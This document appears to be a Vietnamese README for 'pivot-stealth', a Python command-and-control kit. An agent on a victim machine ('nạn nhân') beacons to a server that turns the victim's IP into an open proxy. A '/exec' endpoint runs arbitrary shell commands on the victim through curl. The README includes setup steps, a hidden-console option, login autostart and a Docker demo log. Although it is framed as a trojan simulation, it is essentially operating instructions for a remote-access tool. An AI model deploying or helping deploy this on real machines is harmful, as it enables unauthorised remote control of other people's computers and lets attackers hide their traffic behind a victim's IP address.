# pivot-stealth — Server giữ phiên, dùng IP của client làm proxy ra Internet

## Ý tưởng

```
  [người dùng curl] ──► SERVER (IP công khai cố định) ──► im lặng chờ lệnh
                              ▲  │
       agent tự gọi ra ngoài  │  │  server đẩy lệnh xuống (kết nối do agent mở)
                              │  ▼
                          CLIENT (sau NAT, IP công khai của nó)
                              │
                              ▼  ra Internet bằng IP của client
```

- `agent.py` chạy trên máy client: **tự mở kết nối ra** `SERVER_URL` (POST liên tục, 1s/lần khi rảnh) — không cần IP client, NAT hay mở port gì trên client.
- `server.py` chạy trên máy server IP công khai: giữ "session" của agent, mở proxy cổng 18081. Khi ai đó `curl -x http://SERVER:18081 ...`, server đẩy việc tải xuống cho agent; agent ra Internet bằng mạng của nó rồi trả kết quả về.
- Kết quả: `https://ifconfig.me` qua proxy sẽ ra **IP công cộng của máy client**.

Chỉ cần Python ≥ 3.8 (stdlib, không pip) trên cả hai máy.

## Phiên bản

- `server.py`  — listener C2 (`C2_PORT` 18443) + proxy (`PROXY_PORT` 18081), mặc định bind `0.0.0.0`.
- `agent.py`   — client poll C2; `fetch()` tải URL http://; tunnel byte thô cho CONNECT (https).
- `discover.py` — (tuỳ chọn, cùng LAN) UDP broadcast `C2DISCOVER <TOKEN>` + quét TCP /24; agent dùng khi `SERVER_URL=auto`.
- `rendezvous.py` — (tuỳ chọn) đăng ký IP:port lên MQTT broker công cộng (`vanta/<token>/c2`), dùng khi 2 máy khác mạng và chưa biết IP server.
- `demo/` — 2 mạng Docker tách nhau + relay giả lập IP công khai để kiểm chứng.

## Biến môi trường

| Biến | Mặc định | Ai dùng |
|---|---|---|
| `TOKENS` (hoặc `TOKEN`) | `LAPTOP-TOKEN-999` | server — nhiều token cách nhau bằng `,` |
| `TOKEN` | `LAPTOP-TOKEN-999` | client — phải nằm trong `TOKENS` của server |
| `PROXY_TOKEN` | token đầu tiên | server — chọn client nào phục vụ cổng proxy (1 agent/token) |
| `C2_HOST` / `C2_PORT` | `0.0.0.0` / `18443` | server |
| `PROXY_HOST` / `PROXY_PORT` | `0.0.0.0` / `18081` | server |
| `PROXY_TIMEOUT` | `15` | server — giây chờ agent trả GET http:// |
| `SERVER_URL` | `http://192.168.1.19:18443/` (IP cố định) | client — không cần set gì; `auto` để dùng discover.py |
| `DISC_PORT` | `18444` | server + client (chỉ khi `SERVER_URL=auto`) |

## Cài trên máy khác

### 1) Máy server (Linux VPS / máy có IP công khai)

```bash
# copy thư mục pivot-stealth lên server
cd pivot-stealth
TOKEN=TOKEN-CUA-MAY  python3 server.py
# server in ra: C2 HTTP 0.0.0.0:18443 | Proxy 0.0.0.0:18081 | UDP 18444
```

Mở firewall (nếu có): TCP 18443 (C2) và TCP 18081 (proxy). Không cần mở gì phía client.

### 2) Máy client (nạn nhân, sau NAT / WiFi / 4G)

```bash
cd pivot-stealth
# server chạy không cần env gì (mặc định token LAPTOP-TOKEN-999, bind 0.0.0.0)
SERVER_URL=http://IP-CUA-SERVER:18443/ TOKEN=TOKEN-CUA-MAY python3 agent.py
# log: [OK - HTTP] Đã gửi #1 | Buffer trên Server: 1
```

Windows (cmd — client lẫn server đều chạy được, cùng 1 file):

```bat
chcp 65001
set SERVER_URL=http://IP-CUA-SERVER:18443/
set TOKEN=TOKEN-CUA-MAY
py agent.py
```

- Windows console/pipe được ép UTF-8 (`sys.stdout.reconfigure`, `errors="replace"`) — khỏi `UnicodeEncodeError` khi tiếng Việt bị redirect ra file; chạy `pythonw` thì log bỏ qua (stdout None đã chặn).
- Cửa sổ console KHÔNG tự ẩn khi chạy `py agent.py` (chỉ ẩn nếu đặt `set HIDE_CONSOLE=1`).
- Lần đầu Windows Firewall hỏi `python.exe` -> Allow (server cần vào; client không cần).
- `discover.py` trên Windows: lấy subnet qua UDP route (không cần lệnh `ip`); `SERVER_URL=auto` vẫn dùng broadcast UDP 18444.
- Mặc định client gọi thẳng IP máy server: `192.168.1.19:18443` (chỉ `python3 agent.py`, không cần set env). Muốn trỏ máy khác: `set SERVER_URL=http://IP-KHAC:18443/`.

- Nếu hai máy cùng LAN không biết IP nhau: `SERVER_URL=auto python3 agent.py`.
- Nếu khác mạng hoàn toàn (không biết IP server): chạy `rendezvous.announce(TOKEN, {"host": IP, "c2_port":18443, "proxy_port":18081})` ở server, rồi `SERVER_URL=auto`/tự điền.

### 3) Dùng proxy

```bash
curl -x http://IP-CUA-SERVER:18081 http://example.com/          # GET http (server tải hộ qua agent)
curl -x http://IP-CUA-SERVER:18081 https://example.com/         # CONNECT: tunnel byte thô, TLS đầu-cuối
curl -x http://IP-CUA-SERVER:18081 https://ifconfig.me          # → IP công cộng của máy client
```

Dành cho `curl --proxy`, trình duyệt (HTTP proxy), requests/urllib: `proxies={"http":"http://…:18081","https":"http://…:18081"}`.

## Demo kiểm chứng bằng Docker (2 mạng tách nhau)

`demo/docker-compose.yml` dựng:

- `pivot-server`: mạng `srvnet` **internal: true** → không có gateway Internet, DNS fail.
- `pivot-client`: mạng `clientnet` bridge thường → **có** Internet.
- `demo/relay.py`: đưa cổng server ra ngoài (`host:28081→server:18081`, `host:28443→server:18443`) — đóng vai IP công khai của server (vì Docker không publish port cho mạng internal).

```bash
bash demo/run_demo.sh
```

Kết quả đã chạy thật (17-12):

```
[demo] server container IP = 172.20.0.2 (mạng srvnet internal)
--- 1) server container có Internet không? (phải FAIL)
urllib.error.URLError: <urlopen error [Errno -3] Temporary failure in name resolution>
--- 2) client container có Internet không? (phải 200)
client internet: 200
--- 3) client đã nối tới server chưa?
[OK - HTTP] Đã gửi #3 | Buffer trên Server: 3
--- 4) HTTP qua proxy: curl -> 127.0.0.1:28081 (server) -> client -> example.com
http=200 bytes=577
--- 5) HTTPS qua proxy (CONNECT tunnel, TLS đầu-cuối)
https=200 bytes=577
--- 6) IP công cộng khi đi qua proxy
14.165.203.184
--- 7) client log
[TASK] Server nhờ tải http://example.com/ -> agent ra mạng ngoài lấy...
[TASK] Xong, status=200 -> gửi trả ở request kế tiếp
[TUNNEL] Mở example.com:443 (cid=1)
[TUNNEL] Mở ifconfig.me:443 (cid=2)
```

Điểm mấu chốt: **server container không ra nổi Internet vẫn trả 200 qua proxy** → chứng minh dữ liệu do client container tải. `docker compose -f demo/docker-compose.yml down -v` để dọn.

## Giới hạn hiện tại

- Proxy: >= GET `http://` (body tối đa 2 MB, agent cắt `read(2*1024*1024)`) và >= `CONNECT` https (TLS đầu-cuối, server/agent chỉ chuyển byte). Không parse POST/PUT của proxy.
- 1 agent / token; `PROXY_TOKEN` chọn token được đem ra làm proxy. Muốn nhiều client: cấp `TOKENS=a,b,c`, chạy nhiều server instance hoặc sửa `PROXY_TOKEN` để đổi client.
- Cổng proxy 18081 không có xác thực (ai gọi tới cũng dùng được) — bật firewall IP nguồn nếu cần.
- Agent là client HTTP đơn giản: nếu mạng client có proxy bắt buộc, `ProxyHandler({})` đang bỏ qua biến `http_proxy` (agent tự nối thẳng). Thêm lại nếu cần.
- `discover.py` chỉ cùng broadcast domain (LAN); khác mạng dùng IP trực tiếp hoặc `rendezvous.py`.

## 4) Chạy lệnh trên máy client — `/exec` (mô phỏng trojan)

Cùng cổng C2 18443, chỉ nhận token hợp lệ:

```bash
curl -s -G "http://<IP_SERVER>:18443/exec" \
  --data-urlencode "token=LAPTOP-TOKEN-999" \
  --data-urlencode "cmd=whoami; hostname; uname -a"      # Windows: whoami & hostname & ver
```

- Lệnh chạy trên **máy client** bằng shell của hệ điều hành (`cmd.exe` trên Windows, `/bin/sh` trên Linux), quyền = tài khoản đang chạy agent, `timeout=20s`, trả `stdout+stderr` về server; exit code nằm ở `status` (in ra log server `[EXEC] ... -> rc=`).
- Session nhận lệnh là `PROXY_TOKEN` (mặc định token đứng đầu trong `TOKENS`).
- Token sai / thiếu `cmd` → 404; chưa có agent → 503; agent không phản hồi → 504.
- Token là thứ duy nhất bảo vệ `/exec` — đừng để lộ; không có HTTPS nên bắt được token là chạy được lệnh.
- Windows: lệnh nhiều vế dùng `&` (cmd) hoặc `;` (PowerShell nếu đổi shell); cửa sổ cmd `chcp 65001` để hiện tiếng Việt.

Kịch bản demo từng bước (gồm tự chạy khi login + mô phỏng victim) xem `KICH_BAN_DEMO.md`.
